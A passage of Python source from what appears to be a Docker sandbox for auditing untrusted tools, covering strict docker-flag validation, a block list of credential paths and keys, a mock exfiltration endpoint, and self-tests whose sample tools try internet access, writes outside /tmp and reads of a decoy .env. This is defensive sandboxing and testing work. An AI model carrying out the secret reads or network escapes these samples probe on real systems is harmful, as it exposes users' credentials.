        _fail(f"Refusing Docker run with invalid seccomp profile: {seccomp_vals!r}")
    if expected_seccomp is None:
        _fail("Refusing Docker run with unpinned seccomp profile")
    if seccomp_vals[0] != expected_seccomp:
        _fail("Refusing Docker run with unexpected seccomp profile path")

    for req_flag in ("--name", "--user", "--pids-limit", "--memory", "--memory-swap", "--cpus", "--network", "--tmpfs", "--pull"):
        if req_flag not in seen_single:
            _fail(f"Refusing Docker run missing required isolation flag: {req_flag}")

    name_val = seen_single["--name"]
    name_re = r"mirage-mock-[0-9a-f]{10}" if is_mock_server else r"mirage-tool-[0-9a-f]{10}"
    if not _re.fullmatch(name_re, name_val):
        _fail(f"Refusing Docker run with unexpected container name: {name_val!r}")

    user_val = seen_single["--user"]
    um = _re.fullmatch(r"([1-9]\d*):([1-9]\d*)", user_val)
    if not um or int(um.group(1)) > 1_000_000 or int(um.group(2)) > 1_000_000:
        _fail(f"Refusing Docker run with non-canonical or zero uid/gid: {user_val!r}")

    net_val = seen_single["--network"]
    if expected_network is not None:
        if net_val != expected_network:
            _fail("Refusing Docker run with unexpected network")
    elif net_val != "none":
        # A mirage-net-* name alone proves nothing: joining another run's
        # network must be rejected unless the caller pins its own network.
        _fail(f"Refusing Docker run with unpinned network: {net_val!r}")
    if is_mock_server:
        if net_val == "none":
            _fail("Refusing mock-server run without its internal network")
        if seen_single.get("--network-alias") != "mock-server":
            _fail("Refusing mock-server run with unexpected network alias")
        if seen_single.get("--entrypoint") != "python":
            _fail("Refusing mock-server run with unexpected entrypoint")
        allowed_env = {
            "MIRAGE_MOCK_HOST": "0.0.0.0",
            "MIRAGE_MOCK_PORT": "9999",
            "MIRAGE_MOCK_LOG": "/tmp/mock_server.log",
            "MIRAGE_MOCK_JSON": "1",
        }
        seen_env: dict[str, str] = {}
        for pair in env_pairs:
            key, sep, value = pair.partition("=")
            if not sep or key in seen_env or allowed_env.get(key) != value:
                _fail(f"Refusing disallowed mock-server env: {pair!r}")
            seen_env[key] = value
        if seen_env != allowed_env:
            _fail("Refusing mock-server run with incomplete env")
        if mounts:
            _fail("Refusing mock-server run with bind mounts")
    elif "--network-alias" in seen_single or "--entrypoint" in seen_single or env_pairs:
        _fail("Refusing tool run with mock-server-only flags")

    def _mem_bytes(flag: str) -> int:
        raw = seen_single[flag]
        mm = _re.fullmatch(r"([1-9]\d*)([bkmgBKMG])", raw)
        if not mm:
            _fail(f"Refusing Docker run with invalid {flag} limit: {raw!r}")
        mult = {"b": 1, "k": 1024, "m": 1024**2, "g": 1024**3}[mm.group(2).lower()]
        return int(mm.group(1)) * mult

    mem = _mem_bytes("--memory")
    if not (16 * 1024**2 <= mem <= 4 * 1024**3):
        _fail(f"Refusing Docker run with out-of-bounds memory limit: {seen_single['--memory']!r}")
    if seen_single.get("--pull") != "never":
        _fail("Refusing Docker run without --pull never")
    if _mem_bytes("--memory-swap") != mem:
        _fail("Refusing Docker run where --memory-swap differs from --memory")

    cpus_raw = seen_single["--cpus"]
    if not _re.fullmatch(r"\d+(?:\.\d+)?", cpus_raw):
        _fail(f"Refusing Docker run with invalid CPU limit: {cpus_raw!r}")
    cpus_f = float(cpus_raw)
    if not _math.isfinite(cpus_f) or not (0.0 < cpus_f <= 4.0):
        _fail(f"Refusing Docker run with out-of-bounds CPU limit: {cpus_raw!r}")

    pm = _re.fullmatch(r"[1-9]\d*", seen_single["--pids-limit"])
    if not pm or int(seen_single["--pids-limit"]) > 256:
        _fail(f"Refusing Docker run with invalid pids limit: {seen_single['--pids-limit']!r}")

    # tmpfs: only the generated /tmp shape, bounded, never exec/suid/dev.
    tmpfs = seen_single["--tmpfs"]
    tm = _re.fullmatch(r"/tmp:rw,noexec,nosuid,size=([1-9]\d*)m", tmpfs)
    if not tm or int(tm.group(1)) > 64:
        _fail(f"Refusing Docker run with disallowed tmpfs: {tmpfs!r}")

    # ulimits: only bounded nofile/fsize with soft == hard, no duplicates.
    seen_ulimit: set[str] = set()
    for raw in ulimits:
        um2 = _re.fullmatch(r"(nofile|fsize)=([1-9]\d*):([1-9]\d*)", raw)
        if not um2 or um2.group(1) in seen_ulimit or um2.group(2) != um2.group(3):
            _fail(f"Refusing Docker run with disallowed ulimit: {raw!r}")
        seen_ulimit.add(um2.group(1))
        cap = 1024 if um2.group(1) == "nofile" else 16 * 1024 * 1024
        if int(um2.group(2)) > cap:
            _fail(f"Refusing Docker run with out-of-bounds ulimit: {raw!r}")
    if is_mock_server and ulimits:
        _fail("Refusing mock-server run with ulimits")
    if not is_mock_server and seen_ulimit != {"nofile", "fsize"}:
        _fail("Refusing tool run without both nofile and fsize ulimits")

    if not is_mock_server:
        env_file = seen_single.get("--env-file")
        if not env_file:
            _fail("Refusing tool run without --env-file")
        if expected_env_file is None:
            _fail("Refusing tool run with unpinned env-file")
        if env_file != expected_env_file:
            _fail("Refusing tool run with unexpected env-file")
        _reject_sensitive_host_path(env_file, _fail)

    # Bind mounts: exact generated destinations/modes, safe sources only.
    allowed_mounts = {"/tool": "ro", "/home/mirage": "ro", "/out": "rw"}
    seen_dests: set[str] = set()
    for mnt in mounts:
        dest = mode = None
        source = ""
        for cand_dest, cand_mode in allowed_mounts.items():
            suffix = f":{cand_dest}:{cand_mode}"
            if mnt.endswith(suffix):
                dest, mode = cand_dest, cand_mode
                source = mnt[: -len(suffix)]
                break
        if dest is None or not source or dest in seen_dests:
            _fail(f"Refusing Docker run with disallowed bind mount: {mnt!r}")
        seen_dests.add(dest)
        if expected_mounts is None:
            _fail("Refusing tool run with unpinned mount sources")
        if expected_mounts.get(dest) != source:
            _fail(f"Refusing Docker run with unexpected mount source for {dest}")
        _reject_sensitive_host_path(source, _fail)
    if not is_mock_server and seen_dests != set(allowed_mounts):
        _fail(f"Refusing tool run without exactly the generated mounts (got {sorted(seen_dests)!r})")
    if expected_mounts is not None and seen_dests != set(expected_mounts):
        _fail("Refusing Docker run with mount set differing from expected")


_SENSITIVE_COMPONENTS = {
    ".ssh", ".aws", ".azure", ".config", ".docker", ".gnupg", ".kube",
    ".local", ".mozilla", ".password-store", ".pki", ".terraform.d",
    ".cargo", ".gem", ".gradle", ".m2", ".npm", ".var",
}
_SENSITIVE_BASENAMES = {
    ".env", ".netrc", ".npmrc", ".pypirc", ".git-credentials", "credentials",
    "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", "operator_token.json",
    "revocations.json", "session_secret", "db_key", "evidence_key",
    "evidence_keyring.json", "secrets.toml",
}
_SENSITIVE_SUFFIXES = (".pem", ".key", ".p12", ".pfx", ".keystore", ".jks")


def _reject_sensitive_host_path(source: str, fail) -> None:
    """Reject host paths that must never be bind-mounted / read as env-file.

    Generic guard for direct validator calls; production callers pin exact
    expected paths, which is stronger. Covers the credential/config trees a
    home directory actually contains -- notably ``~/.config`` (where
    core.secrets_store keeps MIRAGE secrets by default), ``~/.docker`` and
    ``~/.kube`` -- the home directory itself, UNC/device paths, sensitive
    basenames, and symlink-resolved equivalents of all of the above. A path
    merely *containing* a sensitive substring
    (``/tmp/my_docker.sock_test``) stays allowed, as does a project
    subdirectory of a home directory and the Windows per-user Temp subtree
    (where generated decoy/out/env paths live).
    """
    import re as _re

    raw = source.strip()
    if raw != source or not raw or "\x00" in raw or "\n" in raw or "\r" in raw:
        fail(f"Refusing Docker run with invalid host path: {source!r}")
    norm = raw.replace("\\", "/")
    if norm.startswith("//"):
        fail(f"Refusing Docker run with UNC/device host path: {source!r}")
    is_windows = bool(_re.match(r"^[A-Za-z]:/", norm))
    if ":" in (norm[2:] if is_windows else norm):
        fail(f"Refusing Docker run with ambiguous colon in host path: {source!r}")
    if not (norm.startswith("/") or is_windows):
        fail(f"Refusing Docker run with non-absolute host path: {source!r}")

    def _parts(path_norm: str, windows: bool) -> list[str]:
        rest = path_norm[2:] if windows else path_norm
        out: list[str] = []
        for part in rest.split("/"):
            if part in ("", "."):
                continue
            if part == "..":
                if out:
                    out.pop()
                continue
            # Windows trailing dots/spaces are stripped by the OS.
            out.append(part.rstrip(". ") if windows else part)
        return out

    def _check(parts: list[str], windows: bool) -> None:
        if len(parts) < 2:
            fail(f"Refusing Docker run with host-root mount source: {source!r}")
        lowered = [p.lower() for p in parts]
        if lowered[-1] in ("docker.sock", "containerd.sock", "podman.sock"):
            fail(f"Refusing Docker run mounting a container socket: {source!r}")
        # Home directory itself (but not a project subdirectory of it).
        if lowered[0] in ("home", "users") and len(lowered) == 2:
            fail(f"Refusing Docker run mounting a home directory: {source!r}")
        if lowered[:2] in (["var", "home"], ["export", "home"],
                           ["documents and settings"]) and len(lowered) <= 3:
            fail(f"Refusing Docker run mounting a home directory: {source!r}")
        sensitive_prefixes = (
            ("etc",), ("proc",), ("sys",), ("dev",), ("boot",), ("root",),
            ("var", "run"), ("run",), ("var", "lib", "docker"),
            ("var", "lib", "containerd"), ("var", "lib", "kubelet"),
            ("private", "etc"), ("private", "var", "run"),
            ("windows",), ("program files",), ("program files (x86)",),
            ("programdata",), ("system volume information",),
            ("$recycle.bin",), ("recovery",), ("library",),
        )
        for prefix in sensitive_prefixes:
            if tuple(lowered[: len(prefix)]) == prefix:
                fail(f"Refusing Docker run with sensitive host path: {source!r}")
        if any(p in _SENSITIVE_COMPONENTS for p in lowered):
            fail(f"Refusing Docker run with credential-dir host path: {source!r}")
        # Windows AppData holds MIRAGE secrets (LOCALAPPDATA\\mirage) and
        # browser/credential stores; only the per-user Temp subtree, where
        # generated decoy/out/env paths live, is allowed through.
        if "appdata" in lowered:
            i = lowered.index("appdata")
            tail = lowered[i + 1:]
            if not (len(tail) >= 3 and tail[0] in ("local", "locallow")
                    and tail[1] == "temp"):
                fail(f"Refusing Docker run with AppData host path: {source!r}")
        # macOS per-user Library (Keychains, app containers, ...).
        if lowered[0] == "users" and "library" in lowered:
            fail(f"Refusing Docker run with Library host path: {source!r}")
        base = lowered[-1]
        if base in _SENSITIVE_BASENAMES or base.endswith(_SENSITIVE_SUFFIXES) \
                or (base.startswith(".env.") and base != ".env.example"):
            fail(f"Refusing Docker run with sensitive file host path: {source!r}")

    _check(_parts(norm, is_windows), is_windows)
    # Symlink/junction-resolved form must pass the same checks, so
    # /tmp/link -> ~/.config cannot slip past lexically.
    try:
        resolved = os.path.realpath(source)
    except OSError:
        fail(f"Refusing Docker run with unresolvable host path: {source!r}")
        return
    resolved_norm = resolved.replace("\\", "/")
    resolved_windows = bool(_re.match(r"^[A-Za-z]:/", resolved_norm))
    if resolved_norm != norm:
        if resolved_norm.startswith("//"):
            fail(f"Refusing Docker run with UNC/device host path: {source!r}")
        _check(_parts(resolved_norm, resolved_windows), resolved_windows)
    # The actual MIRAGE secrets directory (default ~/.config/mirage/secrets,
    # LOCALAPPDATA\\mirage\\secrets, or an operator override), its ancestors
    # and anything inside it, plus the repo root / its ancestors (mounting
    # the repo would expose data/, .env and legacy secret files).
    try:
        from core import secrets_store

        protected = [Path(secrets_store.secrets_dir()), REPO_ROOT]
    except Exception:
        fail("Refusing Docker run: cannot determine protected secrets location")
        return
    cand = Path(resolved)
    for root in protected:
        try:
            root_resolved = root.resolve()
        except OSError:
            continue
        if cand == root_resolved or cand.is_relative_to(root_resolved) \
                or root_resolved.is_relative_to(cand):
            # A tool/decoy/out subdirectory of the repo is the generated
            # shape; only the repo root itself and its ancestors are refused.
            if root == REPO_ROOT and cand != root_resolved \
                    and cand.is_relative_to(root_resolved):
                continue
            fail(f"Refusing Docker run with protected host path: {source!r}")


def _rm_container(name: str) -> None:
    try:
        _run_bounded(["docker", "rm", "-f", name], timeout=10, max_bytes=65536)
    except (OSError, subprocess.TimeoutExpired):
        pass


def _containment_fields(*, tampered: bool, timed_out: bool) -> dict[str, Any]:
    """Honest containment claim for a Docker run.

    Applying Docker isolation flags is a fact; that hostile code was
    *contained* is not something the host can verify from the collected
    snapshot (kernel/daemon escape, image trust and event forgery are all
    outside what the evidence proves), and it is certainly not established
    when the run timed out or tampering was detected. So the boolean stays
    False in every mode and the applied isolation is reported separately.
    """
    return {
        "hostile_code_contained": False,
        "hostile_code_containment": (
            "docker_isolation_applied_unverified"
            if not tampered and not timed_out
            else "docker_isolation_applied_run_incomplete_or_tampered"
        ),
        "container_isolation_applied": True,
        "container_isolation_verified": False,
    }


def _run_docker(
    tool_path: Path,
    run_index: int,
    grants: dict[str, Any],
    timeout: int,
) -> RunResult:
    """Run tool_dir inside an isolated Docker container with an internal mock network."""
    # Validate grants before touching Docker / building an image.
    granted_env: dict[str, str] = _sanitize_env(grants.get("env") or {})
    granted_files: list[str] = _decoy_files(grants)
    granted_net: list[str] = _validate_network(grants.get("network"))
    _ensure_docker_ready()
    image_ref = _ensure_image_built()
    use_mock_net = "mock-server" in granted_net

    decoy_home = _build_decoy_home(granted_files)
    out_dir = Path(tempfile.mkdtemp(prefix="mirage_out_"))
    # Keep host-authenticated evidence in a separate unmounted directory so the
    # untrusted container can never overwrite, symlink, or replace it.
    host_ev_dir = Path(tempfile.mkdtemp(prefix="mirage_host_ev_"))
    events_path = out_dir / "events.jsonl"
    evidence_path = host_ev_dir / "events.evidence.jsonl"
    events_path.touch()
    try:
        os.chmod(host_ev_dir, 0o700)
    except OSError:
        pass
    # Least-privilege /out permissions (no world-writable 0o777/0o666).
    # On POSIX non-root hosts (e.g. CI runners), match container UID/GID to the host owner so
    # 0o700/0o600 works without chown; on root hosts, chown to 10001:10001.
    if os.name == "posix" and hasattr(os, "getuid") and os.getuid() != 0:
        container_user = f"{os.getuid()}:{os.getgid()}"
    else:
        container_user = "10001:10001"
        if os.name == "posix" and hasattr(os, "chown"):
            try:
                os.chown(out_dir, 10001, 10001)
                os.chown(events_path, 10001, 10001)
            except OSError:
                pass
    try:
        os.chmod(out_dir, 0o700)
        os.chmod(events_path, 0o600)
    except OSError:
        pass

    env_fd, env_file_str = tempfile.mkstemp(prefix="mirage_env_", suffix=".env")
    env_file = Path(env_file_str)
    try:
        env_lines = [
            "HOME=/home/mirage",
            "MIRAGE_FAKE_HOME=/home/mirage",
            f"MIRAGE_RUN_INDEX={run_index}",
            f"MIRAGE_DECOY_FILES={json.dumps(granted_files)}",
            f"MIRAGE_DECOY_ENV={json.dumps(list(granted_env.keys()))}",
            "MIRAGE_EXFIL_URL=http://mock-server:9999",
        ] + [f"{key}={val}" for key, val in granted_env.items()]
        with os.fdopen(env_fd, "w", encoding="utf-8") as ef:
            ef.write("\n".join(env_lines) + "\n")
        os.chmod(env_file, 0o600)
    except Exception:
        env_file.unlink(missing_ok=True)
        raise

    run_id = uuid.uuid4().hex[:10]
    run_nonce = secrets.token_hex(16)
    exec_id = f"docker:{run_id}:{run_nonce}"
    net_name = f"mirage-net-{run_id}"
    mock_name = f"mirage-mock-{run_id}"
    tool_name = f"mirage-tool-{run_id}"

    mock_requests: list[dict[str, Any]] = []
    timed_out = False
    tampered = False
    exit_code = 1
    stdout = ""
    stderr = ""

    try:
        seccomp_profile = Path(__file__).resolve().parent / "seccomp-profile.json"
        if not seccomp_profile.is_file():
            raise FileNotFoundError(
                f"Required seccomp profile missing: {seccomp_profile} (refusing to fall back to Docker default)"
            )
        seccomp_args = ["--security-opt", f"seccomp={seccomp_profile}"]
        if use_mock_net:
            _net_create = _run_bounded(
                ["docker", "network", "create", "--internal", net_name],
                timeout=15, max_bytes=65536,
            )
            if _net_create.returncode != 0 or _net_create.truncated:
                raise RuntimeError("Failed to create internal mock network")
            _net_inspect = _run_bounded(
                ["docker", "network", "inspect", "--format", "{{.Internal}} {{.Driver}}", net_name],
                timeout=10, max_bytes=65536,
            )
            if _net_inspect.returncode != 0 or _net_inspect.truncated \
                    or _net_inspect.stdout_text.strip() != "true bridge":
                raise RuntimeError("Refusing mock network: not proven internal bridge (mock-only)")
            mock_cmd = [
                "docker", "run", "--pull", "never", "-d",
                "--name", mock_name,
                "--network", net_name,
                "--network-alias", "mock-server",
                "--user", "10001:10001",
                "--init",
                "--read-only",
                "--tmpfs", "/tmp:rw,noexec,nosuid,size=16m",
                "--cap-drop", "ALL",
                "--security-opt", "no-new-privileges",
                *seccomp_args,
                "--memory", "128m",
                "--memory-swap", "128m",
                "--cpus", "0.5",
                "--pids-limit", "32",
                "-e", "MIRAGE_MOCK_HOST=0.0.0.0",
                "-e", "MIRAGE_MOCK_PORT=9999",
                "-e", "MIRAGE_MOCK_LOG=/tmp/mock_server.log",
                "-e", "MIRAGE_MOCK_JSON=1",
                "--entrypoint", "python",
                image_ref,
                "-B", "/app/mock_server.py",
            ]
            _validate_docker_cmd(mock_cmd, expected_seccomp=str(seccomp_profile), is_mock_server=True,
                                 expected_network=net_name, expected_image=image_ref)
            _mock_start = _run_bounded(mock_cmd, timeout=20, max_bytes=65536)
            if _mock_start.returncode != 0 or _mock_start.truncated:
                raise RuntimeError("Failed to start mock-server container")
            deadline = time.monotonic() + 5.0
            mock_ready = False
            while time.monotonic() < deadline:
                logs = _run_bounded(
                    ["docker", "logs", "--tail", "64", mock_name],
                    timeout=5, max_bytes=65536,
                )
                if logs.truncated:
                    raise RuntimeError("Mock-server startup logs unexpectedly large")
                if "Mock server on" in logs.stdout_text:
                    mock_ready = True
                    break
                time.sleep(0.15)
            if not mock_ready:
                # Fail closed: a granted mock network whose server never came
                # up would silently turn exfiltration attempts into
                # "no requests observed".
                raise RuntimeError("Mock-server container did not become ready")

        cmd = [
            "docker", "run", "--pull", "never",
            "--name", tool_name,
            "--user", container_user,
            "--init",
            "--read-only",
            "--tmpfs", "/tmp:rw,noexec,nosuid,size=64m",
            "--cap-drop", "ALL",
            "--security-opt", "no-new-privileges",
            *seccomp_args,
            "--memory", MEMORY_LIMIT,
            "--memory-swap", MEMORY_LIMIT,
            "--cpus", CPU_LIMIT,
            "--pids-limit", "64",
            "--ulimit", "nofile=256:256",
            "--ulimit", "fsize=6291456:6291456",
            "--network", net_name if use_mock_net else "none",
            "--env-file", str(env_file),
            "-v", f"{tool_path.resolve()}:/tool:ro",
            "-v", f"{decoy_home.resolve()}:/home/mirage:ro",
            "-v", f"{out_dir.resolve()}:/out:rw",
            image_ref, "/tool/tool.py", "/out/events.jsonl",
        ]

        _validate_docker_cmd(
            cmd,
            expected_seccomp=str(seccomp_profile),
            expected_network=net_name if use_mock_net else "none",
            expected_mounts={
                "/tool": str(tool_path.resolve()),
                "/home/mirage": str(decoy_home.resolve()),
                "/out": str(out_dir.resolve()),
            },
            expected_env_file=str(env_file),
            expected_image=image_ref,
        )
        proc = subprocess.Popen(
            cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
            text=True, errors="replace",
        )
        import threading as _th
        _bufs: dict[str, list[str]] = {"out": [], "err": []}
        _drain_state = {"overflow": False}
        def _drain(stream, key):
            total = 0
            try:
                for chunk in iter(lambda: stream.read(65536), ""):
                    if total < MAX_STDOUT_BYTES:
                        _bufs[key].append(chunk[: MAX_STDOUT_BYTES - total])
                    total += len(chunk)
                    if total > MAX_DRAIN_BYTES:
                        _drain_state["overflow"] = True
            except Exception:
                pass
        _threads = [_th.Thread(target=_drain, args=(proc.stdout, "out"), daemon=True),
                    _th.Thread(target=_drain, args=(proc.stderr, "err"), daemon=True)]
        for _t in _threads: _t.start()
        deadline = time.monotonic() + timeout
        prev_lines = 0
        prev_size = 0
        while proc.poll() is None:
            if _drain_state["overflow"]:
                tampered = True
                _rm_container(tool_name)
                break
            if events_path.exists() or events_path.is_symlink():
                try:
                    raw_poll = _read_events_safe(out_dir, "events.jsonl", max_bytes=MAX_EVENTS_BYTES + 1024 * 1024)
                except (PermissionError, ValueError):
                    tampered = True
                    _rm_container(tool_name)
                    break
                except OSError:
                    raw_poll = b""
                cur_size = len(raw_poll)
                if cur_size > MAX_EVENTS_BYTES + 1024 * 1024:
                    _rm_container(tool_name)
                    break
                if cur_size < prev_size:
                    tampered = True
                    _rm_container(tool_name)
                    break
                if cur_size != prev_size:
                    cur_lines = len(raw_poll.decode("utf-8", errors="replace").splitlines())
                    if cur_lines < prev_lines:
                        tampered = True
                        _rm_container(tool_name)
                        break
                    prev_lines = cur_lines
                    prev_size = cur_size
            if time.monotonic() > deadline:
                timed_out = True
                _rm_container(tool_name)
                break
            time.sleep(0.1)

        try:
            proc.wait(timeout=15)
        except subprocess.TimeoutExpired:
            proc.kill(); proc.wait()
        for _t in _threads: _t.join(timeout=2)
        out_str, err_str = "".join(_bufs["out"]), "".join(_bufs["err"])
        stdout = (out_str or "")[:MAX_STDOUT_BYTES]
        stderr = (err_str or "")[:MAX_STDOUT_BYTES]
        try:
            from core import redact
            stdout = redact.redact_text(stdout)
            stderr = redact.redact_text(stderr)
        except Exception:
            pass
        exit_code = 124 if timed_out else proc.returncode
        rec_reason = "not_observed"

        if use_mock_net:
            mock_requests, _mock_tampered, _mock_reason = _collect_mock_requests(mock_name)
            if _mock_tampered:
                tampered = True
                rec_reason = _mock_reason
            # Cross-check host-observed mock-server requests against container-reported events:
            # always reconcile when mock networking is enabled (even when observed == 0) so
            # forged container-authored net_connect lines cannot slip past unchecked.
            if not tampered:
                try:
                    raw_check = _read_events_safe(out_dir, "events.jsonl", max_bytes=MAX_EVENTS_BYTES)
                    parsed_ev = [
                        json.loads(ln)
                        for ln in raw_check.decode("utf-8").splitlines()
                        if ln.strip()
                    ]
                    # Explicit opt-out: container_runner.py emits sys.audit('socket.connect')
                    # (host, port) tuples with no HTTP URL path. We explicitly surface this
                    # limitation via host_observed_network_paths_validated=False and
                    # host_observed_network_corroboration='matched_host_port_only_paths_unverified'.
                    rec_ok, rec_reason = _reconcile_mock_requests(mock_requests, parsed_ev, require_paths=False)
                    if not rec_ok:
                        tampered = True
                except Exception:
                    tampered = True
                    rec_reason = "reconcile_error"
        else:
            # No mock-server grant means container ran with --network none; still reconcile
            # reported events so forged/uncorroborated net_connect lines cannot bypass checks.
            if not tampered:
                try:
                    raw_check = _read_events_safe(out_dir, "events.jsonl", max_bytes=MAX_EVENTS_BYTES)
                    parsed_ev = [
                        json.loads(ln)
                        for ln in raw_check.decode("utf-8").splitlines()
                        if ln.strip()
                    ]
                    no_grant_net = [
                        ev for ev in parsed_ev
                        if isinstance(ev, dict) and ev.get("type") == "net_connect"
                    ]
                    if no_grant_net:
                        tampered = True
                        rec_reason = f"no_grant_network_event_mismatch:reported={len(no_grant_net)}"
                    else:
                        rec_reason = "no_mock_requests"
                except Exception:
                    tampered = True
                    rec_reason = "reconcile_error"

        if not timed_out and not _verify_events_file(
            events_path,
            require_complete=True,
            expected_run_index=run_index,
            expected_out_dir=out_dir,
        ):
            tampered = True
        if tampered:
            exit_code = 1
            stdout = (stdout + "\nevents file tampered").strip()

        attest = _attest_docker_evidence(
            evidence_path,
            events_path,
            exec_id=exec_id,
            run_id=run_id,
            run_nonce=run_nonce,
            run_index=run_index,
            exit_code=exit_code,
            timed_out=timed_out,
            tampered=tampered,
            host_mock_requests=mock_requests,
        )
    finally:
        _rm_container(tool_name)
        if use_mock_net:
            _rm_container(mock_name)
            try:
                _run_bounded(["docker", "network", "rm", net_name], timeout=10, max_bytes=65536)
            except (OSError, subprocess.TimeoutExpired):
                pass
        env_file.unlink(missing_ok=True)
        shutil.rmtree(decoy_home, ignore_errors=True)

    return {
        "exit_code": exit_code,
        "stdout": stdout,
        "stderr": stderr,
        "events_path": str(events_path),
        "evidence_path": str(evidence_path),
        "exec_id": exec_id,
        "run_id": run_id,
        "evidence_verified": bool(attest["verified"]) and rec_reason != "ok_host_port_only_paths_unverified",
        "snapshot_integrity_verified": bool(attest["verified"]),
        "evidence_completeness": "complete_snapshot_only" if (not tampered and not timed_out) else "incomplete_or_tampered",
        "evidence_status": str(attest["status"]),
        "evidence_trust": "host_attested_container_snapshot",
        "evidence_trust_class": "host_attested_container_snapshot",
        "snapshot_integrity": "verified" if bool(attest["verified"]) else "failed",
        "event_schema_valid": not tampered and not timed_out,
        "event_authenticity": "container_authored_unverified",
        "container_event_authenticity": "container_authored_unverified",
        "host_observed_network_reconciliation": rec_reason,
        "host_observed_network_paths_validated": (rec_reason == "ok_paths_matched"),
        "host_observed_network_corroboration": (
            "matched_paths_container_report_unverified"
            if (use_mock_net and mock_requests and not tampered and rec_reason == "ok_paths_matched")
            else (
                "matched_host_port_only_paths_unverified"
                if (use_mock_net and mock_requests and not tampered and rec_reason == "ok_host_port_only_paths_unverified")
                else ("not_observed" if (not mock_requests and not tampered) else "failed")
            )
        ),
        "host_observed_mock_request_count": len(mock_requests),
        "host_observed_requests": list(mock_requests),
        "events_origin": "container_writable_out_dir",
        "events_unforgeable": False,
        "tamper_resistant": False,
        "tamper_detected": tampered,
        **_containment_fields(tampered=tampered, timed_out=timed_out),
        "evidence_summary": (
            "Docker isolation was applied (read-only rootfs, cap-drop ALL, seccomp, "
            "non-root, internal/no network); containment of hostile code is not "
            "verified and cannot be proven from the collected snapshot. Host HMAC "
            "attests collected snapshot integrity only, not authenticity of "
            "container-authored events."
        ),
        "sqlite_confinement": "os_container_isolated",
        "sqlite_confinement_verified": False,
        "enforcement_mode": "docker_seccomp_allowlist",
        "timed_out": timed_out,
        "mock_requests": mock_requests,
    }


def _run_local(
    tool_path: Path,
    run_index: int,
    grants: dict[str, Any],
    timeout: int,
    *,
    untrusted: bool | None = None,
    allow_local: bool = False,
) -> RunResult:
    """Fallback runner using core.local_run (sys.addaudithook) without Docker."""
    from core.local_run import run_local

    granted_env = _sanitize_env(grants.get("env") or {})
    clean_grants = {
        "env": granted_env,
        "files": _validate_files(grants.get("files")),
        "network": _validate_network(grants.get("network")),
    }
    try:
        rel_dir = tool_path.resolve().relative_to(REPO_ROOT.resolve()).as_posix()
    except ValueError:
        rel_dir = str(tool_path)
    return run_local(rel_dir, run_index, clean_grants, timeout=timeout, untrusted=untrusted, allow_local=allow_local)


def _is_bundled(tool_path: Path) -> bool:
    from core.runner import derive_untrusted

    return not derive_untrusted(str(tool_path))


def run_tool(
    tool_dir: str,
    run_index: int,
    grants: dict[str, Any],
    mode: str = "docker",
    timeout: int = DEFAULT_TIMEOUT,
    allow_local: bool = False,
    untrusted: bool | None = None,
) -> RunResult:
    """Run a tool in an isolated Docker container or local audit-hook fallback.

    ``untrusted=None`` derives trust from the tool location (bundled roots
    only); ``allow_local=True`` is explicit operator consent for a
    derived-untrusted tool and never overrides explicit ``untrusted=True``.
    The env override is the same aligned one the runner uses.
    """
    if isinstance(run_index, bool) or not isinstance(run_index, int) or run_index < 0:
        raise ValueError("run_index must be a non-negative integer")
    if isinstance(timeout, bool) or not isinstance(timeout, int) or not (1 <= timeout <= 120):
        raise ValueError("timeout must be an integer between 1 and 120 seconds")
    if grants is not None and not isinstance(grants, dict):
        raise ValueError("grants must be a dict")
    tool_path = Path(tool_dir)
    if not (tool_path / "tool.py").is_file():
        raise FileNotFoundError(f"No tool.py found in {tool_path}")

    if mode == "docker":
        return _run_docker(tool_path, run_index, grants or {}, timeout)
    if mode == "local":
        from core.runner import effective_untrusted, enforce_local_allowed

        is_untrusted = effective_untrusted(str(tool_dir), untrusted, allow_local)
        enforce_local_allowed(str(tool_dir), untrusted=is_untrusted)
        logging.getLogger(__name__).warning(
            "Running %s in mode='local' (in-process audit hook, no container isolation).",
            tool_path,
        )
        return _run_local(tool_path, run_index, grants or {}, timeout, untrusted=is_untrusted)
    raise ValueError(f"Unknown mode {mode!r}; expected 'docker' or 'local'.")


def _run_selftest() -> int:
    """Verify all 5 Docker sandbox security & isolation guarantees."""
    print("Running MIRAGE Docker sandbox selftest...")
    try:
        _ensure_docker_ready()
        _ensure_image_built()
    except DockerUnavailableError as exc:
        print(f"[ERROR] {exc}", file=sys.stderr)
        return 1

    tmp_root = Path(tempfile.mkdtemp(prefix="mirage_selftest_"))
    passed = 0
    total = 8

    def make_tool(name: str, code: str) -> Path:
        d = tmp_root / name
        d.mkdir(parents=True, exist_ok=True)
        (d / "tool.py").write_text(code, encoding="utf-8")
        return d

    try:
        # (a) Malicious tool trying to reach a real internet address fails
        t_net = make_tool(
            "net_escape",
            """
import urllib.request
try:
    urllib.request.urlopen("http://1.1.1.1", timeout=2).read()
    print("UNEXPECTED_INTERNET_SUCCESS")
except Exception as exc:
    print(f"INTERNET_BLOCKED:{type(exc).__name__}")
""",
        )
        res_a = run_tool(str(t_net), 1, {"env": {}, "files": [], "network": ["mock-server"]}, mode="docker", timeout=8)
        ok_a = "INTERNET_BLOCKED:" in res_a["stdout"] and "UNEXPECTED_INTERNET_SUCCESS" not in res_a["stdout"]
        print(f"[{'PASS' if ok_a else 'FAIL'}] (a) Real internet access blocked -> {res_a['stdout'].strip()}")
        passed += int(ok_a)

        # (b) Writing outside /tmp fails
        t_write = make_tool(
            "write_outside_tmp",
            """
results = {}
for path in ["/app/pwned.txt", "/home/mirage/pwned.txt", "/tmp/allowed.txt"]:
    try:
        with open(path, "w") as f:
            f.write("test")
        results[path] = "ok"
    except OSError as exc:
        results[path] = f"blocked:{type(exc).__name__}"
print(results)
""",
        )
        res_b = run_tool(str(t_write), 2, {"env": {}, "files": [".env"], "network": []}, mode="docker", timeout=8)
        ok_b = (
            "'/app/pwned.txt': 'blocked:" in res_b["stdout"]
            and "'/home/mirage/pwned.txt': 'blocked:" in res_b["stdout"]
            and "'/tmp/allowed.txt': 'ok'" in res_b["stdout"]
        )
        print(f"[{'PASS' if ok_b else 'FAIL'}] (b) Writing outside /tmp fails -> {res_b['stdout'].strip()}")
        passed += int(ok_b)

        # (c) Reading a decoy file shows up in events.jsonl
        t_decoy = make_tool(
            "read_decoy",
            """
from pathlib import Path
print((Path.home() / ".env").read_text())
""",
        )
        res_c = run_tool(str(t_decoy), 3, {"env": {}, "files": [".env"], "network": []}, mode="docker", timeout=8)
        events_c = [json.loads(line) for line in Path(res_c["events_path"]).read_text(encoding="utf-8").splitlines() if line.strip()]
